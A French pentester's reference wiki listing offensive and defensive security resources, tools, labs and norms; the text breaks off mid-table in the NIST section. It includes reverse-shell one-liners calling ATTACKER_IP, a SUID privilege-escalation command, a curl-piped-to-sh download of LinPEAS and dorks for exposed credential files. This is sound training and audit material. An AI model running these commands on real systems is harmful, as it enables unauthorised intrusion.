# Wiki Ressources Cybersécurité — Référentiel Complet

> Mes références opérationnelles classées par usage. Chaque ressource listée ici est celle que j'ouvre réellement pendant un CTF, un audit, une recherche de vulnérabilité ou une veille. Pas de padding, pas de listes exhaustives de sites inutiles.

---

## Table des matières

1. [Exploitation & Post-Exploitation](#1-exploitation--post-exploitation)
2. [Sécurité Web & Bug Bounty](#2-sécurité-web--bug-bounty)
3. [Bases de vulnérabilités & CVE](#3-bases-de-vulnérabilités--cve)
4. [Threat Intelligence & Frameworks](#4-threat-intelligence--frameworks)
5. [OSINT & Reconnaissance](#5-osint--reconnaissance)
6. [Cryptographie & Stéganographie](#6-cryptographie--stéganographie)
7. [Reverse Engineering & Forensics](#7-reverse-engineering--forensics)
8. [Entraînement pratique — Labs & CTF](#8-entraînement-pratique--labs--ctf)
9. [GRC, Normes & Référentiels](#9-grc-normes--référentiels)
10. [Documentation officielle des outils](#10-documentation-officielle-des-outils)
11. [Veille & Actualité](#11-veille--actualité)
12. [Cheatsheets & Quick References](#12-cheatsheets--quick-references)
13. [Communautés & Apprentissage](#13-communautés--apprentissage)

---

## 1. Exploitation & Post-Exploitation

### GTFOBins
**https://gtfobins.github.io**

La référence absolue pour l'exploitation de binaires Unix légitimes. Chaque binaire répertorié est accompagné des commandes exactes pour l'utiliser dans les contextes suivants :

| Contexte | Description |
|---------|-------------|
| Shell | Obtenir un shell interactif depuis le binaire |
| SUID | Exploiter un binaire avec le bit SUID positionné |
| Sudo | Exploiter une règle sudo permissive |
| Capabilities | Exploiter une Linux capability assignée |
| CRON | Abus dans une tâche planifiée |
| Limited Shell | Évasion d'un shell restreint (rbash, etc.) |
| File Read / Write | Lecture ou écriture arbitraire de fichiers |
| Reverse Shell | Obtenir un reverse shell via le binaire |
| Bind Shell | Écouter sur un port via le binaire |

**Usage typique :**
```bash
# Je vois python3 avec SUID → je cherche "python" sur GTFOBins
# Résultat immédiat :
python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

**Quand je l'utilise :** immédiatement après `find / -perm -4000 2>/dev/null` ou `sudo -l`. C'est le premier réflexe post-enum en CTF et en pentest Linux.

---

### LOLBAS (Living Off The Land Binaries And Scripts)
**https://lolbas-project.github.io**

L'équivalent Windows de GTFOBins. Répertorie les binaires, scripts et bibliothèques Windows natifs exploitables.

**Catégories couvertes :**
- Execute (exécuter du code arbitraire)
- Download / Upload (transfert de fichiers)
- Compile (compilation de code)
- Bypass UAC / AMSI
- Recon / Dump

**Exemples clés :**

| Binaire | Usage offensif |
|---------|---------------|
| `certutil.exe` | Téléchargement de fichiers, encodage/décodage base64 |
| `mshta.exe` | Exécution de HTA (HTML Application) |
| `regsvr32.exe` | Exécution de DLL, bypass AppLocker |
| `rundll32.exe` | Exécution de DLL, bypass whitelist |
| `wmic.exe` | Exécution de commandes, lateral movement |
| `bitsadmin.exe` | Téléchargement persistant |
| `msiexec.exe` | Installation MSI depuis URL distante |
| `forfiles.exe` | Exécution de commandes via CMD |
| `cmstp.exe` | Bypass AppLocker, exécution de scripts |
| `te.exe` | Exécution de tests (Windows SDK) |

**Quand je l'utilise :** lors d'un post-exploitation Windows où AppLocker ou les politiques d'exécution sont en place. Aussi en défense pour construire des règles de détection.

---

### PayloadsAllTheThings
**https://github.com/swisskyrepo/PayloadsAllTheThings**

La bibliothèque de payloads la plus complète qui existe. Organisée par type de vulnérabilité.

**Structure du repo :**

```
PayloadsAllTheThings/
├── Command Injection/
├── CSV Injection/
├── CRLF Injection/
├── Directory Traversal/
├── File Inclusion/          ← LFI, RFI, path traversal
├── GraphQL Injection/
├── IDOR/
├── Insecure Deserialization/
├── LDAP Injection/
├── NoSQL Injection/
├── OAuth Misconfiguration/
├── Open Redirect/
├── Prototype Pollution/
├── Request Smuggling/
├── Server Side Request Forgery/
├── Server Side Template Injection/ ← SSTI (Jinja2, Twig, Freemarker...)
├── SQL Injection/
├── Type Juggling/
├── Upload Insecure Files/    ← Bypass de filtres upload
├── Web Cache Poisoning/
├── XPATH Injection/
├── XSS Injection/
├── XXE Injection/
└── ...
```

**Chaque dossier contient :**
- Payloads bruts à copier-coller
- Explications du mécanisme
- Bypass de filtres courants
- Outils associés
- Références CVE

**Quand je l'utilise :** dès qu'un input suspect est identifié. Je cherche le type de vuln, je copie les payloads par ordre de priorité.

---

### HackTricks
**https://book.hacktricks.xyz**

La documentation offensive la plus exhaustive sur internet. Rédigée par Carlos Polop (auteur de PEASS-ng). Couvre l'ensemble du pentest du début à la fin.

**Sections incontournables :**

| Section | Contenu |
|---------|---------|
| Pentesting Methodology | Phase par phase, checklist complète |
| Linux Privilege Escalation | Tous les vecteurs avec commandes |
| Windows Privilege Escalation | Tous les vecteurs avec commandes |
| Active Directory | Kerberoasting, BloodHound, PtH, DCSync... |
| Network Services Pentesting | Port par port (21, 22, 25, 53, 80, 139, 445...) |
| Web Vulnerabilities | Chaque vuln OWASP avec exemples réels |
| Cloud Security | AWS, GCP, Azure, K8s |
| Phishing | Techniques et outils |
| Physical attacks | Évasion physique |

**HackTricks Cloud :** https://cloud.hacktricks.xyz
Sous-site dédié exclusivement à AWS, Azure, GCP, K8s.

**Quand je l'utilise :** pour n'importe quelle phase. C'est mon premier réflexe face à un service inconnu ou une technique à approfondir.

---

### PEASS-ng (Privilege Escalation Awesome Scripts Suite)
**https://github.com/carlospolop/PEASS-ng**

Suite d'outils d'énumération pour la PrivEsc automatisée.

| Outil | Cible | Description |
|-------|-------|-------------|
| **LinPEAS** | Linux/macOS | Script bash d'énumération complet |
| **WinPEAS** | Windows | Outil C# / batch d'énumération |
| **MacPEAS** | macOS | Script bash macOS |

**Usage typique :**
```bash
# Transférer et exécuter LinPEAS sur une cible Linux
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh

# Output color-coded : rouge = critique, jaune = intéressant
```

---

### Impacket
**https://github.com/fortra/impacket**

Collection de scripts Python pour les protocoles réseau Windows. Standard de facto pour les attaques AD.

**Scripts clés :**

| Script | Usage |
|--------|-------|
| `psexec.py` | Exécution distante via SMB (comme Sysinternals PsExec) |
| `smbexec.py` | Exécution via SMB sans upload de fichier |
| `wmiexec.py` | Exécution via WMI |
| `secretsdump.py` | Dump des hashes SAM, LSA, NTDS.dit |
| `GetUserSPNs.py` | Kerberoasting |
| `GetNPUsers.py` | AS-REP Roasting |
| `ticketer.py` | Forge de Golden/Silver Tickets |
| `ntlmrelayx.py` | Relay NTLM |
| `smbclient.py` | Client SMB interactif |
| `mssqlclient.py` | Connexion MSSQL |

---

### Exploit-DB
**https://www.exploit-db.com**

Base de données d'exploits publics maintenue par Offensive Security.

**Fonctionnalités :**
- Recherche par CVE, plateforme, type, auteur
- Exploits vérifiés et classés
- GHDB (Google Hacking Database) intégré
- `searchsploit` en CLI (inclus dans Kali)

```bash
# Recherche locale (plus rapide)
searchsploit openssh 7.4
searchsploit -x exploits/linux/remote/43522.py   # examiner un exploit
searchsploit -m exploits/linux/remote/43522.py   # copier dans le répertoire courant
```

---

## 2. Sécurité Web & Bug Bounty

### PortSwigger Web Security Academy
**https://portswigger.net/web-security**

Le meilleur cours gratuit de sécurité web sur internet. Créé par l'équipe de Burp Suite.

**Laboratoires couverts (plus de 250 labs) :**

| Catégorie | Nombre de labs |
|-----------|---------------|
| SQL Injection | 18 |
| XSS | 30+ |
| CSRF | 12 |
| Clickjacking | 5 |
| CORS | 8 |
| XXE | 9 |
| SSRF | 7 |
| HTTP Request Smuggling | 22 |
| OS Command Injection | 5 |
| Server-side Template Injection | 7 |
| Path Traversal | 6 |
| Access Control | 13 |
| Authentication | 14 |
| WebSockets | 4 |
| Insecure Deserialization | 10 |
| Business Logic | 12 |
| OAuth | 6 |
| JWT | 8 |
| GraphQL | 5 |
| Race Conditions | 5 |
| Prototype Pollution | 9 |
| Web Cache Poisoning | 13 |
| Host Header Injection | 7 |

**Format :** théorie + lab pratique sur environnement isolé. Les labs "Apprentice" → "Practitioner" → "Expert" suivent une progression claire. Indispensable avant toute tentative de bug bounty.

---

### OWASP
**https://owasp.org**

Organisation de référence pour la sécurité applicative. Tout est open source et gratuit.

**Ressources OWASP essentielles :**

| Ressource | URL | Usage |
|----------|-----|-------|
| OWASP Top 10 (2021) | https://owasp.org/Top10/ | Référence des 10 risques web majeurs |
| OWASP Testing Guide (OTG) | https://owasp.org/www-project-web-security-testing-guide/ | Méthodologie de test complète |
| OWASP ASVS | https://owasp.org/www-project-application-security-verification-standard/ | Standard de vérification sécurité applicative |
| OWASP Cheat Sheet Series | https://cheatsheetseries.owasp.org/ | Cheatsheets par type de vulnérabilité |
| OWASP SAMM | https://owaspsamm.org/ | Maturité du développement sécurisé |
| OWASP ZAP | https://www.zaproxy.org/ | Scanner web open source (alternative Burp) |
| OWASP Juice Shop | https://owasp.org/www-project-juice-shop/ | Application volontairement vulnérable |
| OWASP Mobile Top 10 | https://owasp.org/www-project-mobile-top-10/ | Risques applicatifs mobiles |
| OWASP API Security Top 10 | https://owasp.org/www-project-api-security/ | Spécifique aux APIs REST/GraphQL |

**OWASP Cheat Sheet Series** est ma référence quotidienne : chaque fiche est concise, à jour, et orientée développeur + testeur.

---

### HackerOne Hacktivity
**https://hackerone.com/hacktivity**

Rapports de bug bounty publics. La meilleure façon de lire des vrais rapports de vulnérabilités sur des cibles réelles.

**Comment l'utiliser :**
- Filtrer par sévérité, programme, type de vulnérabilité
- Lire les rapports "Disclosed" pour comprendre la chaîne d'exploitation
- Identifier les patterns récurrents sur les programmes ciblés

**Autres plateformes bug bounty :**
- **Bugcrowd** : https://www.bugcrowd.com
- **Intigriti** : https://www.intigriti.com (fort en Europe)
- **YesWeHack** : https://www.yeswehack.com (français, actif sur le marché FR)
- **Synack** : plateforme privée, chercheurs sélectionnés

---

### PentestMonkey
**https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet**

La référence des reverse shells. Couvre tous les langages.

**Reverse shells one-liners :**

| Langage | One-liner |
|---------|-----------|
| Bash | `bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1` |
| Python3 | `python3 -c 'import socket,subprocess,os;s=socket.socket(...)'` |
| PHP | `php -r '$sock=fsockopen("ATTACKER_IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3");'` |
| Netcat | `nc -e /bin/sh ATTACKER_IP PORT` |
| Perl | `perl -e 'use Socket;...'` |
| Ruby | `ruby -rsocket -e '...'` |
| PowerShell | `powershell -c "$client = New-Object Net.Sockets.TCPClient..."` |

**Complément :** https://www.revshells.com — générateur de reverse shells en ligne avec toutes les options.

---

## 3. Bases de vulnérabilités & CVE

### NVD — National Vulnerability Database
**https://nvd.nist.gov**

Base officielle du NIST (gouvernement US). Référence pour les scores CVSS officiels.

**Fonctionnalités :**
- Recherche par CVE-ID, mot-clé, score CVSS
- CVSS v2, v3.1 et v4.0
- CWE (Common Weakness Enumeration) associé
- CPE (Common Platform Enumeration) pour identifier les produits affectés
- Flux RSS et API publique

**Différence NVD vs Mitre CVE :**

| NVD (NIST) | Mitre CVE |
|-----------|----------|
| Scores CVSS détaillés | Simple liste de référence |
| Enrichissement après publication | Publication initiale |
| Références, patches, configurations | Identifiant + description courte |

---

### CVE Details
**https://www.cvedetails.com**

Interface graphique plus accessible que NVD. Idéal pour les tendances et statistiques.

**Points forts :**
- Statistiques par produit, éditeur, année
- Top des CVE par score
- Historique des vulnérabilités par version de produit
- Lien direct vers exploits Exploit-DB associés

---

### VulnDB / Packet Storm
**https://packetstormsecurity.com**

Archive d'exploits, advisories, outils, et whitepapers. Complémentaire à Exploit-DB.

---

### Snyk Vulnerability Database
**https://security.snyk.io**

Spécialisée dans les vulnérabilités des dépendances de développement (npm, PyPI, Maven, Go, etc.).

**Usage :** lors d'un audit de composition logicielle (SCA), je croise les dépendances d'un projet avec cette base.

---

### OSV (Open Source Vulnerabilities)
**https://osv.dev**

Base de vulnérabilités open source maintenue par Google. API publique.

**Écosystèmes couverts :** Go, Maven, npm, PyPI, RubyGems, crates.io, NuGet, Linux.

---

## 4. Threat Intelligence & Frameworks

### MITRE ATT&CK
**https://attack.mitre.org**

Le framework de référence pour la description des tactiques, techniques et procédures (TTP) des attaquants.

**Matrices disponibles :**

| Matrice | URL | Cible |
|---------|-----|-------|
| Enterprise | https://attack.mitre.org/matrices/enterprise/ | Windows, Linux, macOS, Cloud, Réseau |
| Mobile | https://attack.mitre.org/matrices/mobile/ | Android, iOS |
| ICS | https://attack.mitre.org/matrices/ics/ | Systèmes industriels (SCADA, PLC) |

**Ressources MITRE connexes :**

| Ressource | URL | Description |
|----------|-----|-------------|
| MITRE D3FEND | https://d3fend.mitre.org | Contre-mesures défensives mappées sur ATT&CK |
| MITRE ATLAS | https://atlas.mitre.org | ATT&CK pour les systèmes d'IA/ML |
| MITRE ENGAGE | https://engage.mitre.org | Opérations d'adversary engagement (deception) |
| MITRE CVE | https://cve.mitre.org | Liste officielle des CVE |
| MITRE CWE | https://cwe.mitre.org | Common Weakness Enumeration (types de failles) |
| MITRE CAPEC | https://capec.mitre.org | Common Attack Pattern Enumeration and Classification |

**ATT&CK Navigator :**
**https://mitre-attack.github.io/attack-navigator/**
Outil de visualisation interactif de la matrice. Je l'utilise pour :
- Cartographier les TTP d'un groupe APT
- Visualiser la couverture de détection d'un SOC
- Planifier des exercices de simulation d'attaque

---

### MITRE ATT&CK Groups
**https://attack.mitre.org/groups/**

Profils détaillés de plus de 130 groupes APT avec :
- Pays d'origine supposé
- Secteurs ciblés
- Logiciels malveillants utilisés
- TTP documentées avec références

**Groupes les plus étudiés :**

| Groupe | Alias | Origine | Secteurs ciblés |
|--------|-------|---------|----------------|
| APT28 | Fancy Bear | Russie (GRU) | Gouvernement, défense, énergie |
| APT29 | Cozy Bear | Russie (SVR) | Gouvernement, Think tanks |
| APT41 | Winnti | Chine | Santé, télécoms, jeux vidéo |
| Lazarus Group | — | Corée du Nord | Finance, cryptomonnaies |
| Sandworm | — | Russie (GRU) | OT/ICS, énergie, Ukraine |
| FIN7 | — | Criminel | Finance, retail, hôtellerie |

---

### MISP (Malware Information Sharing Platform)
**https://www.misp-project.org**

Plateforme open source de partage de threat intelligence. Standard dans les CERT et SOC.

**Fonctionnalités :**
- Partage d'IoC structurés (IPs, hashes, domaines, TTPs)
- Corrélation automatique entre événements
- Flux d'import depuis des sources publiques (OTX, CIRCL, etc.)
- Export vers STIX/TAXII, Snort/Suricata rules, OpenIOC

**Instance publique de démonstration :** https://www.misp-project.org/misp-training/

---

### OpenCTI
**https://github.com/OpenCTI-Platform/opencti**

Plateforme de gestion de la threat intelligence, maintenue par l'ANSSI et Luatix.

**Points forts vs MISP :**
- Interface graphique moderne
- Graphe de relations entre entités (acteurs, malwares, TTPs, IoC)
- Native STIX 2.1
- Connecteurs vers MITRE ATT&CK, MISP, VirusTotal, Shodan

---

### Mandiant / Google Threat Intelligence
**https://www.mandiant.com/resources**

Rapports de threat intelligence de très haute qualité sur les APT. Références académiques du domaine.

**Autres fournisseurs de TI reconnus :**

| Fournisseur | URL | Spécialité |
|------------|-----|-----------|
| CrowdStrike Intelligence | https://www.crowdstrike.com/resources/ | APT naming (Bear, Panda, Kitten...) |
| Recorded Future | https://www.recordedfuture.com/resources | Dark web + OSINT |
| Kaspersky Threat Intel | https://securelist.com | APT techniques détaillées |
| SentinelOne Research | https://www.sentinelone.com/blog/ | Malware analysis |
| Proofpoint Threat Insight | https://www.proofpoint.com/us/blog/threat-insight | Phishing, email threats |
| Group-IB | https://www.group-ib.com/resources/research/ | Cybercriminalité, fraude |

---

### AlienVault OTX (Open Threat Exchange)
**https://otx.alienvault.com**

Communauté de partage de threat intelligence open source. Gratuit.

**Fonctionnalités :**
- Soumission et consultation d'IoC
- Pulses (collections d'IoC thématiques)
- API gratuite pour intégration SIEM/SOAR
- Corrélation automatique avec les rapports publics

---

### VirusTotal
**https://www.virustotal.com**

Analyse de fichiers, URLs, IPs et domaines via 70+ moteurs antivirus et outils.

**Fonctionnalités essentielles :**
- Analyse statique + dynamic sandbox
- Relations entre fichiers (dropped, contacted IPs, similar samples)
- API REST (quota gratuit limité, plans payants)
- VT Graph : visualisation des relations entre IoC
- Recherche par hash (MD5, SHA1, SHA256)

```bash
# Recherche par hash en CLI (avec clé API)
curl --request GET \
  --url 'https://www.virustotal.com/api/v3/files/[SHA256_HASH]' \
  --header 'x-apikey: MA_CLE_API'
```

---

### Shodan
**https://www.shodan.io**

Moteur de recherche pour les appareils connectés à Internet. Indispensable en reconnaissance.

**Requêtes Shodan utiles :**

```
# Trouver des panneaux d'admin exposés
http.title:"Admin Panel"

# Caméras IP
product:"Hikvision IP Camera"

# Serveurs Elasticsearch non authentifiés
product:"Elastic" port:9200

# Instances Redis exposées
product:"Redis" port:6379

# Citrix exposés
product:"Citrix NetScaler"

# Filtres combinés
org:"Orange Business" port:3389 country:"FR"

# Vulnérabilités CVE spécifiques
vuln:CVE-2021-44228    (Log4Shell)
```

**Alternatives :**
- **Censys** : https://search.censys.io — plus orienté certificats et ASN
- **FOFA** : https://fofa.info — moteur chinois, fort sur l'Asie
- **Netlas** : https://netlas.io
- **ZoomEye** : https://www.zoomeye.org
- **GreyNoise** : https://www.greynoise.io — distingue le bruit de scan massif des attaques ciblées

---

## 5. OSINT & Reconnaissance

### OSINT Framework
**https://osintframework.com**

Arbre interactif de toutes les ressources OSINT organisées par catégorie. Point d'entrée visuel parfait.

**Catégories couvertes :** username, email, domaine, IP, images, documents, personnes, entreprises, réseaux sociaux, darknet, métadonnées...

---

### Maltego
**https://www.maltego.com**

Outil de visualisation et de corrélation OSINT. Standard en investigation et threat intelligence.

**Version gratuite :** Maltego CE (Community Edition) — limité à 12 entités par graphe.

**Transforms disponibles :** DNS, WHOIS, réseaux sociaux, Shodan, VirusTotal, Have I Been Pwned, etc.

---

### theHarvester
**https://github.com/laramies/theHarvester**

Collecte d'emails, sous-domaines, IPs, URLs depuis des sources publiques.

```bash
theHarvester -d exemple.com -b google,bing,dnsdumpster,crtsh -l 500
```

---

### Ressources OSINT spécialisées

**Domaines & DNS :**

| Outil | URL | Usage |
|-------|-----|-------|
| DNSdumpster | https://dnsdumpster.com | Cartographie DNS + MX + hosts |
| SecurityTrails | https://securitytrails.com | Historique DNS, sous-domaines |
| crt.sh | https://crt.sh | Certificats TLS (découverte sous-domaines) |
| Subfinder | https://github.com/projectdiscovery/subfinder | Énumération sous-domaines |
| Amass | https://github.com/owasp-amass/amass | Cartographie d'assets (OWASP) |
| dnsx | https://github.com/projectdiscovery/dnsx | Résolution DNS en masse |

**Emails & identités :**

| Outil | URL | Usage |
|-------|-----|-------|
| Hunter.io | https://hunter.io | Emails associés à un domaine |
| Have I Been Pwned | https://haveibeenpwned.com | Breaches contenant un email |
| Dehashed | https://dehashed.com | Breaches + mots de passe leakés |
| Holehe | https://github.com/megadose/holehe | Existence d'un compte sur 120+ services |

**Métadonnées :**

| Outil | URL | Usage |
|-------|-----|-------|
| ExifTool | https://exiftool.org | Extraction de métadonnées (images, docs) |
| FOCA | https://github.com/ElevenPaths/FOCA | Métadonnées de documents Office/PDF |

**Google Dorks (GHDB) :**
**https://www.exploit-db.com/google-hacking-database**

Collection de requêtes Google avancées pour trouver des fichiers sensibles exposés.

```
site:exemple.com filetype:pdf "confidentiel"
intitle:"index of" "passwd"
inurl:"/wp-content/uploads/" filetype:sql
site:exemple.com ext:env OR ext:log OR ext:bak
"index of /" "parent directory" inurl:ftp
```

---

## 6. Cryptographie & Stéganographie

### CyberChef
**https://gchq.github.io/CyberChef**

L'outil couteau-suisse pour tout ce qui touche à l'encodage, le décodage, le chiffrement et l'analyse de données. Développé par le GCHQ (renseignement britannique).

**Opérations disponibles (plus de 300) :**
- Encodage : Base64, Base32, Base58, Hex, URL, HTML entities, ROT13, Caesar
- Chiffrement : AES, DES, Blowfish, RSA, XOR
- Compression : Gzip, Zlib, Bzip2, Deflate
- Hachage : MD5, SHA-1/256/512, HMAC, bcrypt
- Analyse : fréquence de caractères, entropie, magic (détection automatique)
- Parsing : JSON, XML, JWT, certificats X.509

**"Magic" mode :** CyberChef détecte automatiquement l'encodage d'une chaîne et propose les décodages probables. Indispensable en CTF.

---

### dCode.fr
**https://www.dcode.fr**

Site français de référence pour les chiffrements classiques et la cryptanalyse.

**Couvre :**
- Tous les chiffrements historiques (Vigenère, Playfair, Hill, Rail Fence, Atbash...)
- Codes (Morse, Braille, ASCII, Unicode, Baudot...)
- Analyse de fréquence
- Détection automatique du type de chiffrement
- Puzzles et CTF crypto

---

### Hashes.com / CrackStation
**https://hashes.com/en/decrypt/hash**
**https://crackstation.net**

Tables arc-en-ciel et dictionnaires précalculés pour le crackage de hashes.

**CrackStation :** 1,5 milliard de mots de passe précalculés. Efficace sur MD5, SHA-1, SHA-256.

---

### HashCat
**https://hashcat.net/hashcat/**

L'outil de crackage de mots de passe le plus performant. GPU-accelerated.

```bash
# Modes d'attaque
-a 0  : dictionnaire
-a 1  : combinaison
-a 3  : brute force / masque
-a 6  : dictionnaire + masque
-a 7  : masque + dictionnaire

# Types de hash courants
-m 0     : MD5
-m 100   : SHA-1
-m 1000  : NTLM
-m 1800  : sha512crypt (Linux /etc/shadow)
-m 3200  : bcrypt
-m 5500  : NetNTLMv1
-m 5600  : NetNTLMv2
-m 13100 : Kerberos TGS-REP (Kerberoasting)
-m 18200 : Kerberos AS-REP (AS-REP Roasting)

# Exemple Kerberoasting
hashcat -m 13100 ticket.hash wordlists/rockyou.txt --rules-file rules/best64.rule
```

**Wordlists de référence :**
- **RockYou** : incluse dans Kali, 14M de mots de passe
- **SecLists** : https://github.com/danielmiessler/SecLists — collection massive (mots de passe, usernames, fuzzing, payloads)

---

### Stéganographie

| Outil | URL | Usage |
|-------|-----|-------|
| StegSolve | https://github.com/zardus/ctf-tools/tree/master/stegsolve | Analyse de plans de bits d'images |
| zsteg | https://github.com/zed-q/zsteg | Détection de données cachées dans PNG/BMP |
| steghide | http://steghide.sourceforge.net | Extraction de données cachées (JPEG) |
| binwalk | https://github.com/ReFirmLabs/binwalk | Extraction de fichiers embarqués |
| Stegoveritas | https://github.com/bannsec/stegoVeritas | Analyse complète d'images |
| pngcheck | http://www.libpng.org/pub/png/apps/pngcheck.html | Validation et analyse de chunks PNG |

---

## 7. Reverse Engineering & Forensics

### Ghidra
**https://ghidra-sre.org**

Outil de reverse engineering développé et open sourcé par la NSA. Gratuit et très puissant.

**Fonctionnalités :**
- Désassemblage multi-architecture (x86, ARM, MIPS, PPC...)
- Décompilation automatique en pseudo-C
- Analyse dynamique (debug intégré)
- Support des scripts Python/Java
- Analyse de firmware et de bibliothèques

---

### IDA Pro / IDA Free
**https://hex-rays.com/ida-free/**

Le désassembleur professionnel de référence. IDA Free est disponible gratuitement pour usage non commercial.

---

### Ressources RE & Forensics

**Analyse statique :**

| Outil | URL | Usage |
|-------|-----|-------|
| PEStudio | https://www.winitor.com | Analyse statique d'exécutables Windows |
| DIE (Detect-It-Easy) | https://github.com/horsicq/Detect-It-Easy | Identifier packer, compilateur, architecture |
| ExeinfoPE | http://exeinfo.atwebpages.com | Identification packer |
| strings | Built-in Linux | Extraction de chaînes ASCII/Unicode |
| radare2 | https://radare.org | Framework RE open source en CLI |
| Binary Ninja | https://binary.ninja | Alternative moderne à IDA |

**Analyse dynamique :**

| Outil | URL | Usage |
|-------|-----|-------|
| x64dbg | https://x64dbg.com | Debugger Windows 32/64 bits (open source) |
| OllyDbg | http://www.ollydbg.de | Debugger legacy Windows 32 bits |
| WinDbg | Microsoft Docs | Debugger kernel Windows |
| Process Monitor (Procmon) | Sysinternals | Activité fichier/registre/réseau en temps réel |
| Process Hacker | https://processhacker.sourceforge.io | Visualisation avancée des processus |

**Sandboxes en ligne :**

| Sandbox | URL | Particularité |
|---------|-----|--------------|
| Any.run | https://any.run | Interactive, MITRE ATT&CK mapping |
| Hybrid Analysis | https://www.hybrid-analysis.com | Gratuit, multi-environnements |
| Joe Sandbox | https://www.joesandbox.com | Très détaillé, rapport complet |
| Triage | https://tria.ge | Rapide, API disponible |
| MalwareBazaar | https://bazaar.abuse.ch | Upload et téléchargement de malware connus |

**Forensics disque & mémoire :**

| Outil | URL | Usage |
|-------|-----|-------|
| Volatility 3 | https://github.com/volatilityfoundation/volatility3 | Analyse de dumps RAM |
| Autopsy | https://www.autopsy.com | Interface GUI pour analyse forensics |
| The Sleuth Kit | https://www.sleuthkit.org | CLI forensics (base d'Autopsy) |
| FTK Imager | https://www.exterro.com | Acquisition d'image disque |
| dd / dcfldd | Linux built-in | Copie forensique de disque |
| YARA | https://virustotal.github.io/yara/ | Règles de détection de patterns malveillants |

---

## 8. Entraînement pratique — Labs & CTF

### TryHackMe
**https://tryhackme.com**

Plateforme d'apprentissage pratique avec des rooms guidées. Idéale pour débuter.

**Paths recommandés :**

| Path | Niveau | Contenu |
|------|--------|---------|
| Pre-Security | Débutant | Réseau, Linux, Web basics |
| Complete Beginner | Débutant | Intro pentest, Burp, Metasploit |
| Jr Penetration Tester | Intermédiaire | Méthodologie complète, AD |
| SOC Level 1 | Intermédiaire | Analyse de logs, SIEM, DFIR |
| Red Teaming | Avancé | C2, évasion, AD avancé |
| Cyber Defense | Intermédiaire | Blue team complète |

**Format :** rooms thématiques, machines à explorer via VPN navigateur, pas d'installation requise.

---

### Hack The Box
**https://www.hackthebox.com**

La plateforme de référence pour les tests d'intrusion. Niveau plus élevé que TryHackMe.

**Composantes :**

| Section | Description |
|---------|-------------|
| Machines | Boxes Linux/Windows à compromettre |
| Challenges | CTF thématiques (Web, Crypto, RE, Forensics...) |
| Pro Labs | Environnements d'entreprise complets (Offshore, RastaLabs, APTLabs) |
| Academy | Cours structurés avec labs (HTB Academy) |
| Battlegrounds | Compétitions en temps réel |

**HTB Academy :** https://academy.hackthebox.com — cours gratuits en partie, très bien structurés.

---

### Root-Me
**https://www.root-me.org**

Plateforme française avec plus de 500 challenges. Très fort sur le web et la crypto.

**Catégories :**
- Web — Client / Web — Serveur
- Réseau
- Cryptanalyse
- Stéganographie
- Forensique
- Réaliste (scénarios d'entreprise)
- Programmation
- Cracking

**Avantage :** contenu en français, communauté active, accessible sans abonnement payant.

---

### PicoCTF
**https://picoctf.org**

CTF permanent organisé par Carnegie Mellon University. Orienté enseignement.

**Idéal pour :** débuter les CTF, comprendre les bases sans pression de compétition.

---

### VulnHub
**https://www.vulnhub.com**

Machines virtuelles volontairement vulnérables à télécharger et tester localement.

**Avantage :** pratique hors ligne, accès libre, très large catalogue.

---

### OWASP WebGoat / Juice Shop
**https://github.com/WebGoat/WebGoat**
**https://github.com/juice-shop/juice-shop**

Applications web volontairement vulnérables à déployer en local pour s'entraîner sur les vulnérabilités OWASP.

---

### CTFtime
**https://ctftime.org**

Calendrier et classement mondial des compétitions CTF. Indispensable pour suivre les événements.

**Fonctionnalités :**
- Calendrier des CTF à venir
- Write-ups publics après chaque compétition
- Classement des équipes mondiales
- Recherche par catégorie (Jeopardy, Attack-Defense, Mixed)

**Write-ups :** lire les write-ups après les CTF est l'une des meilleures façons de progresser.

---

### Autres labs spécialisés

| Plateforme | URL | Spécialité |
|-----------|-----|-----------|
| PentesterLab | https://pentesterlab.com | Web, certificats de progression |
| SANS Holiday Hack | https://www.holidayhackchallenge.com | CTF annuel SANS (excellent niveau) |
| Pwnedlabs | https://pwnedlabs.io | Cloud (AWS, Azure) |
| CloudGoat | https://github.com/RhinoSecurityLabs/cloudgoat | AWS vulnérable (Rhino Security) |
| DVWA | https://github.com/digininja/DVWA | Web vulnérable (PHP classique) |
| Metasploitable | Rapid7 | Linux vulnérable pour Metasploit |

---

## 9. GRC, Normes & Référentiels

### ANSSI
**https://www.ssi.gouv.fr**

L'autorité nationale française en cybersécurité. Toutes les publications sont gratuites.

**Ressources ANSSI indispensables :**

| Ressource | URL | Description |
|----------|-----|-------------|
| Guides & Recommandations | https://www.ssi.gouv.fr/entreprise/publications/guides/ | Guides techniques par thématique |
| EBIOS RM | https://www.ssi.gouv.fr/guide/ebios-risk-manager-la-methode/ | Méthode + outil officiel |
| SecNumAcadémie | https://secnumacademie.gouv.fr | MOOC cybersécurité gratuit + certification |
| Panorama de la cybermenace | Annuel | Rapport de threat intelligence national |
| Bonnes pratiques RGS | https://www.ssi.gouv.fr/entreprise/reglementation/rgs/ | Référentiel Général de Sécurité |
| Référentiel PAMS | — | Protection des Accès avec Mots de passe |
| Guides configuration | — | Hardening Windows, Linux, iOS, Android... |

**Guides ANSSI particulièrement utiles :**
- Guide d'hygiène informatique (42 mesures)
- Recommandations de sécurité relatives à TLS
- Recommandations relatives à l'authentification multifacteur
- Sécurité des architectures reposant sur le cloud
- Recommandations sur la sécurisation des systèmes Linux

---

### ISO Online Browsing Platform
**https://www.iso.org/obp/ui/**

Consultation gratuite du titre et résumé des normes ISO. L'accès complet est payant.

**Normes ISO cybersécurité essentielles :**

| Norme | Titre | Usage |
|-------|-------|-------|
| ISO/IEC 27001:2022 | SMSI — Exigences | Certification organisationnelle |
| ISO/IEC 27002:2022 | Contrôles de sécurité | Guide d'implémentation 27001 |
| ISO/IEC 27005:2022 | Gestion des risques | Méthode de risk management |
| ISO/IEC 27017:2015 | Sécurité cloud | Extension 27002 pour le cloud |
| ISO/IEC 27018:2019 | PII dans le cloud | Protection données personnelles |
| ISO/IEC 27035 | Gestion des incidents | Processus de réponse |
| ISO/IEC 27701:2019 | PIMS (extension RGPD) | Privacy Information Management |

---

### NIST Cybersecurity Framework
**https://www.nist.gov/cyberframework**

Framework américain de référence pour la gestion de la cybersécurité. Version 2.0 publiée en 2024.

**6 fonctions CSF 2.0 :**

| Fonction | Description |
|----------|-------------|
| GOVERN | Gouvernance et stratégie cyber |
